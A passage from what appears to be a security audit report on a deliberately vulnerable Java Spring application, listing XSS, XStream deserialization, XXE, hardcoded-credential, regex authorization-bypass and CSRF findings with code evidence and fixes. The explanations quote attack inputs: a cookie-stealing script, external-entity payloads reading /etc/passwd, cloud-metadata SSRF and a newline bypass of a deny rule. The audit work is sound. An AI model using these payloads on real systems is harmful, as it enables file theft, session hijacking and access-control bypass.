- **Explanation**: The `xss` request parameter is returned verbatim in the HTTP response body with `@ResponseBody` and no output encoding. A `String` return value is written as-is, and since the controller returns a plain `String` (rendered as `text/html` in this application), an attacker can craft a URL such as `/xss/reflect?xss=<script>alert(document.cookie)</script>` and send it to a victim. The injected script executes in the context of the application's origin, enabling cookie theft, session hijacking, and arbitrary actions on behalf of the victim. The `encode()` helper exists in the same class (used by `/xss/safe`) but is not applied here.

### [HIGH] Stored XSS via attacker-controlled cookie value echoed back
- **File**: `src/main/java/org/joychou/controller/XSS.java:42-44`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/stored/store")
@ResponseBody
public String store(String xss, HttpServletResponse response) {
    Cookie cookie = new Cookie("xss", xss);
    response.addCookie(cookie);
    return "Set param into cookie";
}
```
- **Explanation**: The `xss` request parameter is stored into a cookie without any validation or encoding. The payload persists in the victim's browser (or can be set via a crafted request/subdomain cookie injection) and is later reflected unencoded by the `/xss/stored/show` endpoint (line 57-58), which returns `@CookieValue("xss") String xss` directly. An attacker who lures a victim to `/xss/stored/store?xss=<script>...</script>` (or plants the cookie via an adjacent subdomain) achieves persistent script execution whenever the victim visits `/xss/stored/show`, leading to session hijacking and account compromise. Note also that cookie values containing illegal characters (spaces, semicolons) cause `IllegalArgumentException`, but the security impact is the unencoded storage and reflection of the payload.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Unsafe XStream deserialization leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28-29`
- **CWE**: CWE-502
- **Evidence**:
```
String xml = WebUtils.getRequestBody(request);
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The endpoint deserializes attacker-controlled XML from the request body with XStream configured with `AnyTypePermission.ANY`, which disables XStream's security framework entirely and allows arbitrary class instantiation during deserialization. An attacker can POST a crafted XML payload (e.g., gadget chains such as `EventHandler`/`ProcessBuilder`-based chains, or the CVE-2019-10173 / CVE-2020-26217 style payloads depending on the library version) to `/xstream` with `Content-Type` irrelevant since the body is read raw. Successful exploitation results in remote code execution on the server, and even on patched XStream versions (≥1.4.11) the explicit `AnyTypePermission.ANY` re-enables the vulnerable behavior, as noted in the code comment itself. The fix is to remove `AnyTypePermission.ANY` and use a strict allow-list (e.g., `xstream.allowTypesByWildcard(...)`) for only the domain classes that need deserializing.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XML External Entity (XXE) injection in XMLReader endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:53-54`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The XMLReader is created with default settings, which allow external DTDs and external entities. An attacker POSTs an XML document containing a malicious DTD (e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">`) to `/xxe/xmlReader/vuln`. The parser resolves the external entity, enabling arbitrary local file read, SSRF to internal services (e.g., cloud metadata endpoints), and potential denial of service via entity expansion ("billion laughs").

### [HIGH] XML External Entity (XXE) injection in SAXBuilder (JDOM2) endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:92-94`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: `SAXBuilder` is instantiated with no hardening features (no `disallow-doctype-decl`, no disabling of external entities). A POST to `/xxe/SAXBuilder/vuln` with a crafted DTD causes the parser to fetch external entities, allowing local file disclosure, internal network SSRF, and entity-expansion DoS.

### [HIGH] XML External Entity (XXE) injection in SAXReader (dom4j) endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:129-131`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: dom4j `SAXReader` with default configuration resolves external entities and DTDs. An attacker POSTs XML with an external entity to `/xxe/SAXReader/vuln` to read arbitrary files from the server, perform SSRF against internal services, or trigger entity-expansion denial of service.

### [HIGH] XML External Entity (XXE) injection in SAXParser endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:166-168`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: `SAXParserFactory.newInstance()` defaults do not disable DTDs or external entities. A crafted XML payload POSTed to `/xxe/SAXParser/vuln` is parsed with external entity resolution enabled, allowing arbitrary file read, SSRF to internal hosts, and billion-laughs DoS.

### [HIGH] XML External Entity (XXE) injection in Digester endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:204-205`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: Apache Commons Digester wraps a default SAX parser without disabling external entities. A POST to `/xxe/Digester/vuln` with a malicious DTD causes the underlying parser to resolve external entities, enabling local file disclosure, SSRF, and entity-expansion DoS.

### [HIGH] XML External Entity (XXE) injection with response echo in DocumentBuilder endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:239-255`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
...
buf.append(String.format("%s: %s\n", node.getNodeName(), node.getTextContent()));
...
return buf.toString();
```
- **Explanation**: `DocumentBuilderFactory` is used with default (insecure) settings, and — unlike the other vulnerable endpoints — the parsed node content is returned directly in the HTTP response. An attacker POSTs XML with an external entity (e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">` referenced inside a node) to `/xxe/DocumentBuilder/vuln` and receives the file contents in the response body, making this a non-blind XXE with direct arbitrary file read, plus SSRF and DoS potential.

### [HIGH] XXE via XInclude in DocumentBuilder endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:292-298`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
...
Document document = db.parse(is);  // parse xml
```
- **Explanation**: XInclude support is explicitly enabled without any parser hardening. An attacker POSTs XML using `<xi:include href="file:///etc/passwd" parse="text"/>` (or an `http://` href for SSRF) to `/xxe/DocumentBuilder/xinclude/vuln`. XInclude resolution reads the target resource into the document, enabling local file disclosure and internal SSRF.

### [HIGH] XML External Entity (XXE) injection in XMLReader via SAXParser endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:348-351`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The XMLReader obtained from an unhardened `SAXParserFactory` resolves external entities and DTDs by default. A crafted XML payload POSTed to `/xxe/XMLReader/vuln` allows arbitrary file read, SSRF against internal services, and entity-expansion denial of service.

### [HIGH] XML External Entity (XXE) injection in dom4j DocumentHelper endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```
String body = WebUtils.getRequestBody(req);
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText` parses attacker-controlled XML with default dom4j settings. On dom4j versions prior to 2.1.1 (the fix noted in the code comment requires upgrading), external ENTITY declarations are resolved. A POST to `/xxe/DocumentHelper/vuln` with a malicious DTD enables local file read, SSRF, and entity-expansion DoS. Exploitability depends on the dom4j dependency version being < 2.1.1.

### [HIGH] XXE in Spring Data XMLBeam projection endpoint (CVE-2018-1259)
- **File**: `src/main/java/org/joychou/controller/XXE.java:419-427`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
    try {
        logger.info(user.toString());
        return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
```
- **Explanation**: The `@ProjectedPayload`/`@XBRead` annotation causes Spring Data (with XMLBeam, per CVE-2018-1259) to parse the request body as XML with an unhardened parser, allowing external entity resolution. An attacker sends an XML payload with a malicious DTD to `/xxe/xmlbeam/vuln`; the entity is expanded when `user.getUserName()` (XPath `//userName`) is evaluated and reflected in the response, enabling arbitrary file read and SSRF. Affected Spring Data Commons versions prior to the CVE-2018-1259 fix (1.13.11/Ingalls SR11, 2.0.6/Kay SR6).

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) Injection in XLSX parsing
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint accepts an attacker-controlled file upload and passes its stream directly to `XSSFWorkbook`, which parses the XLSX package's internal XML parts (e.g., `[Content_Types].xml`) with an XML parser that has external entity resolution enabled when using vulnerable Apache POI versions (≤ 3.10, per the class's own documentation). An attacker crafts a malicious `.xlsx` containing an external entity (e.g., pointing to `file:///etc/passwd` or an internal HTTP service) and uploads it. The parsed entity content can be exfiltrated by embedding it in cell values, which the endpoint returns in the response body (`sbResult.toString()`), enabling arbitrary local file read and SSRF against internal services. Depending on the parser configuration, this can also lead to denial of service (billion laughs / entity expansion, present in POI ≤ 3.14). Fix: upgrade poi-ooxml to ≥ 3.15, or explicitly disable DTDs/external entities on the underlying XML parser.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XXE via malicious xlsx file parsed by xlsx-streamer
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: The endpoint accepts an attacker-controlled file upload and parses it with `com.monitorjbl.xlsx.StreamingReader`. xlsx-streamer versions prior to 2.1.0 internally parse the embedded XML parts (e.g., `xl/workbook.xml`) of the XLSX (a ZIP archive) using an XML parser without disabling external entities or DTDs. An attacker crafts an `.xlsx` containing an XML part with a malicious DTD such as `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` and uploads it. The XML parser resolves the external entity, enabling arbitrary local file reads, SSRF to internal services (e.g., cloud metadata endpoints via `http://169.254.169.254/`), and potentially denial of service via billion-laughs entity expansion. Depending on how parse errors or row content are surfaced back to the client, exfiltrated data can be retrieved directly; otherwise it can be exfiltrated out-of-band via external DTD fetches. The fix is to upgrade xlsx-streamer to 2.1.0+ (which disables external entities) or configure a hardened XML parser.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded plaintext credentials in in-memory authentication
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113`
- **CWE**: CWE-798
- **Evidence**:
```java
.withUser("joychou").password("joychou123").roles("USER").and()
.withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: Valid usernames and passwords (`joychou`/`joychou123`, `admin`/`admin123`) are hardcoded in the source. Anyone with access to the codebase (or the compiled artifact, since strings remain in the class constant pool) obtains valid credentials, including the `ADMIN` role. Passwords should be externalized (e.g., `{bcrypt}` encoded values loaded from a secure secret store).

### [HIGH] Authorization bypass of regex-based deny rule via newline (CVE-2022-22978 pattern)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:79`
- **CWE**: CWE-863
- **Evidence**:
```java
.regexMatchers("/black_path.*").denyAll()    // 如果正则匹配到/black_path，则forbidden
```
- **Explanation**: `RegexRequestMatcher` uses `request.getServletPath()`, and the pattern `/black_path.*` uses `.` which does not match newline characters. A request whose servlet path contains an encoded newline, e.g. `/black_path%0afoo` (or `/black_path\n...` depending on the container), fails to match the regex, so `denyAll()` is skipped and the request falls through to `.anyRequest().authenticated()`. The intentionally blocked "black path" becomes reachable, defeating the access-control rule. This is exactly the vulnerable pattern of Spring Security CVE-2022-22978 (unpredictable newline handling in `RegexRequestMatcher` with `.*`). The rule should use `antMatchers("/black_path/**")` or a regex that explicitly handles newlines (e.g. `(?s)` / `[\s\S]`).

### [MEDIUM] CSRF protection disabled by default and globally toggleable
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:32`
- **CWE**: CWE-352
- **Evidence**:
```java
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
```
- **Explanation**: The custom `csrfRequestMatcher` (lines 53–55) returns `false` (no CSRF validation) unless the `joychou.security.csrf.enabled` property is explicitly set, and the field is initialized to `false`. If the property is missing or misconfigured in any environment, CSRF protection is silently disabled for the entire application, allowing an attacker to forge state-changing requests (e.g., POSTs) on behalf of an authenticated victim. Additionally, the protection method list (`csrfMethod`) is externally configurable, so a misconfiguration (e.g., empty method list) silently disables validation. CSRF enablement should not be a runtime toggle defaulting to off.

_No other vulnerabilities found._

## src/main/resources/logback-online.xml

_No vulnerabilities found._
